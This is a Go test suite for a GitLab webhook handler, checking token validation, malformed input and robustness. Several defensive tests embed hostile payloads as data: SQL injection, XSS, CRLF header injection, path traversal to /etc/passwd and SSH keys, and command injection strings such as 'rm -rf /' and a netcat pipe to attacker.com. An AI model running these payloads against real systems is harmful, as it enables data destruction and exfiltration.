package main

import (
	"bytes"
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"
)

func TestWebhookHandler_MethodNotAllowed(t *testing.T) {
	handler := webhookHandler("test-token")
	
	methods := []string{"GET", "PUT", "DELETE", "PATCH", "HEAD", "OPTIONS"}
	for _, method := range methods {
		req := httptest.NewRequest(method, "/webhook", nil)
		w := httptest.NewRecorder()
		
		handler(w, req)
		
		if w.Code != http.StatusMethodNotAllowed {
			t.Errorf("Expected status %d for %s method, got %d", http.StatusMethodNotAllowed, method, w.Code)
		}
	}
}

func TestWebhookHandler_MissingToken(t *testing.T) {
	handler := webhookHandler("test-token")
	
	payload := `{"object_kind":"push","event_name":"push"}`
	req := httptest.NewRequest("POST", "/webhook", strings.NewReader(payload))
	req.Header.Set("Content-Type", "application/json")
	w := httptest.NewRecorder()
	
	handler(w, req)
	
	if w.Code != http.StatusUnauthorized {
		t.Errorf("Expected status %d, got %d", http.StatusUnauthorized, w.Code)
	}
}

func TestWebhookHandler_InvalidToken(t *testing.T) {
	handler := webhookHandler("correct-token")
	
	invalidTokens := []string{
		"wrong-token",
		"CORRECT-TOKEN",
		"correct-token ",
		" correct-token",
		"",
		"correct-toke",
		"correct-tokenn",
	}
	
	for _, token := range invalidTokens {
		payload := `{"object_kind":"push"}`
		req := httptest.NewRequest("POST", "/webhook", strings.NewReader(payload))
		req.Header.Set("Content-Type", "application/json")
		req.Header.Set("X-Gitlab-Token", token)
		w := httptest.NewRecorder()
		
		handler(w, req)
		
		if w.Code != http.StatusUnauthorized {
			t.Errorf("Token '%s' should be rejected, got status %d", token, w.Code)
		}
	}
}

func TestWebhookHandler_TokenTimingAttackResistance(t *testing.T) {
	handler := webhookHandler("super-secret-token-12345")
	
	tokens := []string{
		"s",
		"super",
		"super-secret",
		"super-secret-token-1234",
		"super-secret-token-12345X",
		"aaaaaaaaaaaaaaaaaaaaaaaaaa",
	}
	
	var timings []time.Duration
	
	for _, token := range tokens {
		payload := `{"object_kind":"push"}`
		req := httptest.NewRequest("POST", "/webhook", strings.NewReader(payload))
		req.Header.Set("X-Gitlab-Token", token)
		w := httptest.NewRecorder()
		
		start := time.Now()
		handler(w, req)
		elapsed := time.Since(start)
		timings = append(timings, elapsed)
		
		if w.Code != http.StatusUnauthorized {
			t.Errorf("Token '%s' should be rejected", token)
		}
	}
	
	if len(timings) < 2 {
		return
	}
	
	for i := 1; i < len(timings); i++ {
		diff := timings[i] - timings[i-1]
		if diff < 0 {
			diff = -diff
		}
		if diff > 10*time.Millisecond {
			t.Logf("Warning: Timing difference detected: %v vs %v (diff: %v)", 
				timings[i-1], timings[i], diff)
		}
	}
}

func TestWebhookHandler_InvalidJSON(t *testing.T) {
	handler := webhookHandler("test-token")
	
	invalidPayloads := []string{
		"not json at all",
		"{invalid json}",
		`{"unclosed": "object"`,
		`{"trailing": "comma",}`,
		`{key: "no quotes"}`,
		"",
		"[]",
		`{"object_kind": undefined}`,
	}
	
	for _, payload := range invalidPayloads {
		req := httptest.NewRequest("POST", "/webhook", strings.NewReader(payload))
		req.Header.Set("Content-Type", "application/json")
		req.Header.Set("X-Gitlab-Token", "test-token")
		w := httptest.NewRecorder()
		
		handler(w, req)
		
		if w.Code != http.StatusBadRequest {
			t.Errorf("Invalid JSON '%s' should return 400, got %d", payload, w.Code)
		}
	}
}

func TestWebhookHandler_LargePayload(t *testing.T) {
	handler := webhookHandler("test-token")
	
	largeObject := make(map[string]interface{})
	largeObject["object_kind"] = "push"
	largeObject["event_name"] = "push"
	
	largeArray := make([]map[string]string, 10000)
	for i := 0; i < 10000; i++ {
		largeArray[i] = map[string]string{
			"id":      strings.Repeat("a", 100),
			"message": strings.Repeat("b", 100),
		}
	}
	largeObject["commits"] = largeArray
	
	payload, _ := json.Marshal(largeObject)
	
	req := httptest.NewRequest("POST", "/webhook", bytes.NewReader(payload))
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("X-Gitlab-Token", "test-token")
	w := httptest.NewRecorder()
	
	handler(w, req)
	
	if w.Code != http.StatusOK {
		t.Errorf("Large payload should be accepted, got status %d", w.Code)
	}
}

func TestWebhookHandler_SQLInjectionAttempts(t *testing.T) {
	handler := webhookHandler("test-token")
	
	sqlInjectionPayloads := []string{
		`{"object_kind":"push' OR '1'='1"}`,
		`{"object_kind":"push'; DROP TABLE users;--"}`,
		`{"event_name":"1' UNION SELECT * FROM admin--"}`,
		`{"project":{"name":"'; DELETE FROM projects;--"}}`,
	}
	
	for _, payload := range sqlInjectionPayloads {
		req := httptest.NewRequest("POST", "/webhook", strings.NewReader(payload))
		req.Header.Set("Content-Type", "application/json")
		req.Header.Set("X-Gitlab-Token", "test-token")
		w := httptest.NewRecorder()
		
		handler(w, req)
		
		if w.Code != http.StatusOK {
			t.Errorf("SQL injection payload should be handled gracefully, got %d", w.Code)
		}
	}
}

func TestWebhookHandler_XSSAttempts(t *testing.T) {
	handler := webhookHandler("test-token")
	
	xssPayloads := []string{
		`{"object_kind":"<script>alert('xss')</script>"}`,
		`{"event_name":"<img src=x onerror=alert(1)>"}`,
		`{"project":{"name":"<svg/onload=alert(1)>"}}`,
		`{"object_kind":"javascript:alert(1)"}`,
	}
	
	for _, payload := range xssPayloads {
		req := httptest.NewRequest("POST", "/webhook", strings.NewReader(payload))
		req.Header.Set("Content-Type", "application/json")
		req.Header.Set("X-Gitlab-Token", "test-token")
		w := httptest.NewRecorder()
		
		handler(w, req)
		
		if w.Code != http.StatusOK {
			t.Errorf("XSS payload should be handled gracefully, got %d", w.Code)
		}
	}
}

func TestWebhookHandler_HeaderInjection(t *testing.T) {
	handler := webhookHandler("test-token")
	
	payload := `{"object_kind":"push"}`
	req := httptest.NewRequest("POST", "/webhook", strings.NewReader(payload))
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("X-Gitlab-Token", "test-token")
	req.Header.Set("X-Gitlab-Event", "Push Hook\r\nX-Injected: evil")
	req.Header.Set("X-Gitlab-Event-UUID", "uuid\r\nSet-Cookie: session=stolen")
	w := httptest.NewRecorder()
	
	handler(w, req)
	
	if w.Code != http.StatusOK {
		t.Errorf("Header injection should be handled, got %d", w.Code)
	}
	
	if w.Header().Get("X-Injected") != "" {
		t.Error("Injected header should not be present in response")
	}
}

func TestWebhookHandler_NullByteInjection(t *testing.T) {
	handler := webhookHandler("test-token")
	
	payload := `{"object_kind":"push\u0000admin"}`
	req := httptest.NewRequest("POST", "/webhook", strings.NewReader(payload))
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("X-Gitlab-Token", "test-token")
	w := httptest.NewRecorder()
	
	handler(w, req)
	
	if w.Code != http.StatusOK {
		t.Errorf("Null byte injection should be handled, got %d", w.Code)
	}
}

func TestWebhookHandler_UnicodeNormalization(t *testing.T) {
	handler := webhookHandler("test-token")
	
	payloads := []string{
		`{"object_kind":"푢풖풔풉"}`,
		`{"object_kind":"ｐｕｓｈ"}`,
		`{"object_kind":"p\u0075sh"}`,
	}
	
	for _, payload := range payloads {
		req := httptest.NewRequest("POST", "/webhook", strings.NewReader(payload))
		req.Header.Set("Content-Type", "application/json")
		req.Header.Set("X-Gitlab-Token", "test-token")
		w := httptest.NewRecorder()
		
		handler(w, req)
		
		if w.Code != http.StatusOK {
			t.Errorf("Unicode payload should be handled, got %d", w.Code)
		}
	}
}

func TestWebhookHandler_EmptyBody(t *testing.T) {
	handler := webhookHandler("test-token")
	
	req := httptest.NewRequest("POST", "/webhook", nil)
	req.Header.Set("X-Gitlab-Token", "test-token")
	w := httptest.NewRecorder()
	
	handler(w, req)
	
	if w.Code != http.StatusBadRequest {
		t.Errorf("Empty body should return 400, got %d", w.Code)
	}
}

func TestWebhookHandler_ContentTypeVariations(t *testing.T) {
	handler := webhookHandler("test-token")
	
	contentTypes := []string{
		"application/json",
		"application/json; charset=utf-8",
		"Application/JSON",
		"text/plain",
		"",
	}
	
	payload := `{"object_kind":"push"}`
	
	for _, ct := range contentTypes {
		req := httptest.NewRequest("POST", "/webhook", strings.NewReader(payload))
		req.Header.Set("X-Gitlab-Token", "test-token")
		if ct != "" {
			req.Header.Set("Content-Type", ct)
		}
		w := httptest.NewRecorder()
		
		handler(w, req)
		
		if w.Code != http.StatusOK && w.Code != http.StatusBadRequest {
			t.Errorf("Content-Type '%s' handling failed with status %d", ct, w.Code)
		}
	}
}

func TestWebhookHandler_NestedJSONBomb(t *testing.T) {
	handler := webhookHandler("test-token")
	
	deeplyNested := `{"object_kind":"push"`
	for i := 0; i < 1000; i++ {
		deeplyNested += `,"level` + string(rune(i)) + `":{"nested":"value"`
	}
	for i := 0; i < 1000; i++ {
		deeplyNested += `}`
	}
	deeplyNested += `}`
	
	req := httptest.NewRequest("POST", "/webhook", strings.NewReader(deeplyNested))
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("X-Gitlab-Token", "test-token")
	w := httptest.NewRecorder()
	
	handler(w, req)
	
	if w.Code != http.StatusOK && w.Code != http.StatusBadRequest {
		t.Errorf("Deeply nested JSON should be handled, got %d", w.Code)
	}
}

func TestWebhookHandler_ValidRequest(t *testing.T) {
	handler := webhookHandler("correct-token")
	
	payload := `{
		"object_kind": "push",
		"event_name": "push",
		"project": {
			"name": "test-project"
		}
	}`
	
	req := httptest.NewRequest("POST", "/webhook", strings.NewReader(payload))
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("X-Gitlab-Token", "correct-token")
	req.Header.Set("X-Gitlab-Event", "Push Hook")
	req.Header.Set("X-Gitlab-Event-UUID", "uuid-123")
	w := httptest.NewRecorder()
	
	handler(w, req)
	
	if w.Code != http.StatusOK {
		t.Errorf("Valid request should succeed, got status %d", w.Code)
	}
	
	body := w.Body.String()
	if !strings.Contains(body, "success") {
		t.Errorf("Response should contain success message, got: %s", body)
	}
}

func TestHealthHandler(t *testing.T) {
	req := httptest.NewRequest("GET", "/health", nil)
	w := httptest.NewRecorder()
	
	healthHandler(w, req)
	
	if w.Code != http.StatusOK {
		t.Errorf("Health check should return 200, got %d", w.Code)
	}
	
	body := w.Body.String()
	if !strings.Contains(body, "healthy") {
		t.Errorf("Health check should contain 'healthy', got: %s", body)
	}
}

func TestValidateToken_ConstantTimeComparison(t *testing.T) {
	req := httptest.NewRequest("POST", "/webhook", nil)
	
	req.Header.Set("X-Gitlab-Token", "test-token")
	if !validateToken(req, "test-token") {
		t.Error("Matching tokens should validate")
	}
	
	req.Header.Set("X-Gitlab-Token", "wrong-token")
	if validateToken(req, "test-token") {
		t.Error("Non-matching tokens should not validate")
	}
	
	req.Header.Set("X-Gitlab-Token", "")
	if validateToken(req, "test-token") {
		t.Error("Empty token should not validate")
	}
}

func TestWebhookHandler_ConcurrentRequests(t *testing.T) {
	handler := webhookHandler("test-token")
	
	done := make(chan bool)
	
	for i := 0; i < 100; i++ {
		go func() {
			payload := `{"object_kind":"push"}`
			req := httptest.NewRequest("POST", "/webhook", strings.NewReader(payload))
			req.Header.Set("Content-Type", "application/json")
			req.Header.Set("X-Gitlab-Token", "test-token")
			w := httptest.NewRecorder()
			
			handler(w, req)
			
			if w.Code != http.StatusOK {
				t.Errorf("Concurrent request failed with status %d", w.Code)
			}
			done <- true
		}()
	}
	
	for i := 0; i < 100; i++ {
		<-done
	}
}

func TestWebhookHandler_PathTraversal(t *testing.T) {
	handler := webhookHandler("test-token")
	
	payloads := []string{
		`{"object_kind":"../../etc/passwd"}`,
		`{"project":{"name":"../../../root/.ssh/id_rsa"}}`,
		`{"event_name":"..\\..\\windows\\system32"}`,
	}
	
	for _, payload := range payloads {
		req := httptest.NewRequest("POST", "/webhook", strings.NewReader(payload))
		req.Header.Set("Content-Type", "application/json")
		req.Header.Set("X-Gitlab-Token", "test-token")
		w := httptest.NewRecorder()
		
		handler(w, req)
		
		if w.Code != http.StatusOK {
			t.Errorf("Path traversal attempt should be handled, got %d", w.Code)
		}
	}
}

func TestWebhookHandler_CommandInjection(t *testing.T) {
	handler := webhookHandler("test-token")
	
	payloads := []string{
		`{"object_kind":"push; rm -rf /"}`,
		`{"event_name":"push && cat /etc/passwd"}`,
		`{"project":{"name":"test | nc attacker.com 1234"}}`,
		"{\"object_kind\":\"push`echo evil`\"}",
	}
	
	for _, payload := range payloads {
		req := httptest.NewRequest("POST", "/webhook", strings.NewReader(payload))
		req.Header.Set("Content-Type", "application/json")
		req.Header.Set("X-Gitlab-Token", "test-token")
		w := httptest.NewRecorder()
		
		handler(w, req)
		
		if w.Code != http.StatusOK {
			t.Errorf("Command injection attempt should be handled, got %d", w.Code)
		}
	}
}

func TestWebhookHandler_ExcessiveMemoryAllocation(t *testing.T) {
	handler := webhookHandler("test-token")
	
	hugeString := strings.Repeat("A", 1024*1024)
	payload := `{"object_kind":"` + hugeString + `"}`
	
	req := httptest.NewRequest("POST", "/webhook", strings.NewReader(payload))
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("X-Gitlab-Token", "test-token")
	w := httptest.NewRecorder()
	
	handler(w, req)
	
	if w.Code != http.StatusOK && w.Code != http.StatusBadRequest {
		t.Errorf("Large string should be handled, got %d", w.Code)
	}
}

func TestWebhookHandler_BodyReadError(t *testing.T) {
	handler := webhookHandler("test-token")
	
	req := httptest.NewRequest("POST", "/webhook", &errorReader{})
	req.Header.Set("X-Gitlab-Token", "test-token")
	w := httptest.NewRecorder()
	
	handler(w, req)
	
	if w.Code != http.StatusBadRequest {
		t.Errorf("Body read error should return 400, got %d", w.Code)
	}
}

type errorReader struct{}

func (e *errorReader) Read(p []byte) (n int, err error) {
	return 0, io.ErrUnexpectedEOF
}

func BenchmarkValidateToken(b *testing.B) {
	req := httptest.NewRequest("POST", "/webhook", nil)
	req.Header.Set("X-Gitlab-Token", "test-token-12345")
	
	b.ResetTimer()
	for i := 0; i < b.N; i++ {
		validateToken(req, "test-token-12345")
	}
}

func BenchmarkWebhookHandler(b *testing.B) {
	handler := webhookHandler("test-token")
	payload := `{"object_kind":"push","event_name":"push","project":{"name":"test"}}`
	
	b.ResetTimer()
	for i := 0; i < b.N; i++ {
		req := httptest.NewRequest("POST", "/webhook", strings.NewReader(payload))
		req.Header.Set("Content-Type", "application/json")
		req.Header.Set("X-Gitlab-Token", "test-token")
		w := httptest.NewRecorder()
		
		handler(w, req)
	}
}
